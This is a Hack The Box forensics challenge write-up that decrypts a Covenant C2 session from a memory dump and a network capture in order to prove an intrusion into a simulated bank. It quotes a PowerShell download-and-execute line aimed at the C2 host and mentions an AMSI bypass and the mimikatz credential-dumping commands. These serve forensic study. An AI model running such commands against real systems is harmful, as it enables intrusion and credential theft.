---
type: challenge
platform: Hack The Box
category: "forensics"
difficulty: "hard"
status: Documents
date_started: 2021-12-22
date_completed: 2021-12-22
tags:
  - htb
  - challenge
---

# Acknowledge the corn

## Overview

**Category:** forensics
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2021-12-22

> [!note] Challenge Scenario
>
> > A banking-sector client was targeted by a known APT group. Endpoint protection
> > raised alerts about an offensive open-source tool found on a client workstation.
> > Incident response retrieved a dump of the malicious process and a network capture
> > of the attack. Determine whether the actors actually penetrated the network.
> > Files (ZIP password `hackthebox`): `powershell.dmp` (~302 MB) and `capture.pcap`.
>
> We are given a memory dump of a `powershell` process and a network capture of a
> C2 session. The goal is to prove (or disprove) network penetration and recover
> the flag hidden inside the attacker's activity.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### 1. PCAP recon — identifying the C2

```bash
tshark -r capture.pcap -q -z conv,tcp
```

A **single** TCP conversation: victim `192.168.1.8` ⇄ C2 `192.168.1.11:80` (HTTP).

The HTTP traffic shows:

- Initial `GET /byp.ps1` and `GET /dwn.ps1` (stager download).
- Repeated `GET`/`POST` to `/en-us/test.html`, `/en-us/docs.html`,
  `/en-us/index.html` with `User-Agent: Mozilla/5.0 (Windows NT 6.1) ... Chrome/41.0.2228.0 Safari/537.36`
  and a `SESSIONID` cookie.
- Responses are fake `Hello World!` HTML pages, with the real payload base64-blob
  hidden after a `// Hello World!` comment.

These URIs + fake HTML + cookie routing are the **default HTTP profile of the
Covenant C2 framework's Grunt implant** — the "offensive open-source tool" the
EDR flagged.

### 2. Extract and deobfuscate the stager

```bash
tshark -r capture.pcap --export-objects http,export
```

- `byp.ps1` — an obfuscated AMSI bypass ending in
  `iex (new-object net.webclient).DownloadString('http://192.168.1.11/dwn.ps1')`.
- `dwn.ps1` — a one-liner: `[Convert]::FromBase64String('...')` fed into an
  `IO.Compression.DeflateStream` (raw DEFLATE).

Decompress the embedded blob — it is a .NET PE (`MZ` header):

```python
import base64, zlib, re
b64 = re.search(r"FromBase64String\('([^']+)'\)", open("dwn.ps1").read()).group(1)
pe  = zlib.decompress(base64.b64decode(b64), -15)   # -15 = raw DEFLATE, no header
open("stager.exe","wb").write(pe)
assert pe[:2] == b"MZ"
```

`strings` on the PE reveals `GruntStager`, `ExecuteStager`, `CovenantCertHash`,
`HMACSHA256` — confirming a **Covenant Grunt** stager.

Extracting the .NET `ldstr` UTF-16LE string literals yields the implant config:

- **C2 URL**: `http://192.168.1.11:80`
- **SetupAESKey** (base64, 32 bytes): `e+MPqFZXA52Kx1xuTPTK6M/HtJkjq/0dfBJUsSJfzQw=`

### 3. Covenant message format

POST bodies are **hex-encoded ASCII** of the form `i=<routing>&data=<base64>`.
The base64 decodes to JSON — a `GruntEncryptedMessage`:

```json
{
  "GUID": "...",
  "Type": 0,
  "Meta": "",
  "IV": "<b64>",
  "EncryptedMessage": "<b64>",
  "HMAC": "<b64>"
}
```

Server responses embed the same base64 inside the fake HTML (after `// Hello World!`).

Covenant crypto: **AES-256-CBC** for confidentiality + **HMAC-SHA256** for
integrity. **Critical detail**: the HMAC is computed over the **raw ciphertext
bytes only** (NOT `IV || ciphertext`). Getting this wrong causes every key-scan
to fail — it was the cause of an initial dead end.

### 4. Staging handshake (uses SetupAESKey)

- **Frame 11** (`Type=0`, client→server): AES-decrypt with `SetupAESKey` →
  `<RSAKeyValue><Modulus>...</Modulus><Exponent>AQAB</Exponent></RSAKeyValue>`,
  the Grunt's freshly generated RSA **public** key. HMAC verifies with `SetupAESKey`.
- **Frame 12** (`Type=1`, server→client): AES-decrypt with `SetupAESKey` →
  exactly **256 random bytes** = the new session AES key, **RSA-encrypted with the
  Grunt's public key**. HMAC verifies with `SetupAESKey`.

After staging, all subsequent messages use the negotiated **session key**, not
`SetupAESKey`. The RSA private key was not recoverable as XML from the dump, so we
recover the session AES key directly.

## Exploitation

### Indicators of Compromise

- C2 server: `192.168.1.11:80` (HTTP)
- URIs: `/byp.ps1`, `/dwn.ps1`, `/en-us/test.html`, `/en-us/docs.html`, `/en-us/index.html`
- User-Agent: `Mozilla/5.0 (Windows NT 6.1) ... Chrome/41.0.2228.0 Safari/537.36`
- Victim host: `HTBBANK-WS01`; user `bank_administrator` (NTLM `89c1661d40221233b4434f7787cb7e32`)
- Tools/TTPs: Covenant Grunt, AMSI bypass, mimikatz (`token::elevate`, `lsadump::sam`), keylogger

### 5. Recover the session key from the dump (HMAC oracle)

The 32-byte session key lives in memory after the implant decrypted it. We pick a
small session message (frame 19, `Type=2`/Stage2, 16-byte ciphertext) and brute
every byte offset in the 302 MB dump as a candidate 32-byte key, testing
`HMAC-SHA256(K, ciphertext) == HMAC`. A full mmap scan finishes in ~30 s once the
correct HMAC input (**raw ciphertext**) is used.

```python
import mmap, hmac, hashlib

CT   = bytes.fromhex("....")   # frame 19 EncryptedMessage (raw ciphertext)
WANT = bytes.fromhex("....")   # frame 19 HMAC


with open("powershell.dmp","rb") as f:
    mm = mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ)
    n  = len(mm)
    for off in range(n - 32):
        k = mm[off:off+32]
        if hmac.new(k, CT, hashlib.sha256).digest() == WANT:
            print("KEY @", hex(off), k.hex()); break
```

Recovered **session AES key** (base64) `k6Xh4OEESrjNtykri43F7NzjND8tPGCTsMXTSiZWyBI=`
at offset `0xfcc6e4`.

> The first scan attempt failed because it hashed `IV || ciphertext`. Correcting
> the HMAC input to the raw ciphertext made the scan succeed immediately.

### 6. Decrypt the full C2 session

```python
import base64, json
from Crypto.Cipher import AES
from Crypto.Hash import HMAC, SHA256

KEY = base64.b64decode("k6Xh4OEESrjNtykri43F7NzjND8tPGCTsMXTSiZWyBI=")

def decrypt(msg):                       # msg = GruntEncryptedMessage dict
    iv  = base64.b64decode(msg["IV"])
    ct  = base64.b64decode(msg["EncryptedMessage"])
    mac = base64.b64decode(msg["HMAC"])
    h = HMAC.new(KEY, ct, SHA256); h.verify(mac)   # HMAC over raw CT only
    pt = AES.new(KEY, AES.MODE_CBC, iv).decrypt(ct)
    return pt[:-pt[-1]]                              # strip PKCS7
```

Highlights from the decrypted traffic:

- **Initial check-in** (`Type=0`): `integrity=3`, `process=powershell`,
  `userDomainName=HTBBANK-WS01`, `userName=bank_administrator`,
  `ipAddress=10.0.2.15`, `hostname=HTBBANK-WS01`, OS Windows 10.0.19042.
- Server tasks the Grunt with **.NET Assemblies** (base64 DEFLATE-compressed),
  e.g. process listing / Seatbelt-style enumeration.
- **mimikatz**: `token::elevate` → impersonated `NT AUTHORITY\SYSTEM`;
  `lsadump::sam` → dumped SysKey/SAMKey and NTLM hashes (Administrator,
  WDAGUtilityAccount, `bank_administrator` = `89c1661d40221233b4434f7787cb7e32`).
- A **keylogger** was deployed (status `2` streaming output frames), capturing the
  admin typing into Microsoft Edge "Admin Login - Profile 1".

### 7. Reconstruct the flag from keylogger output

Keylogger output frames (in order: **327, 331, 335, 339, 343, 347, 351**) contain
literal `lshiftkey`/`LSHIFTKEY` tokens representing Shift presses (noise). Strip
them and concatenate the remaining keystrokes in frame order:

```python
import re
frames = [327, 331, 335, 339, 343, 347, 351]
out = "".join(decrypt(keylog[f]) for f in frames)        # decrypted keystrokes
flag = re.sub(r"lshiftkey", "", out, flags=re.IGNORECASE)
print(flag)
# adm_bankHTB{REDACTED}
```

The cleaned stream is `adm_bankHTB{REDACTED}`.

### Scenario answer

**YES — the attackers penetrated the network.** They achieved code execution,
escalated to SYSTEM via token impersonation, dumped SAM/NTLM credentials with
mimikatz, and ran a keylogger that captured the administrator's credentials (and
the flag).

> [!info] Tools Used
>
> - `python3`
> - `strings`
> - `zlib`
> - `tshark`
> - `wireshark`
> - `pycryptodome`
> - `mmap`

## Flag

`HTB{...}`
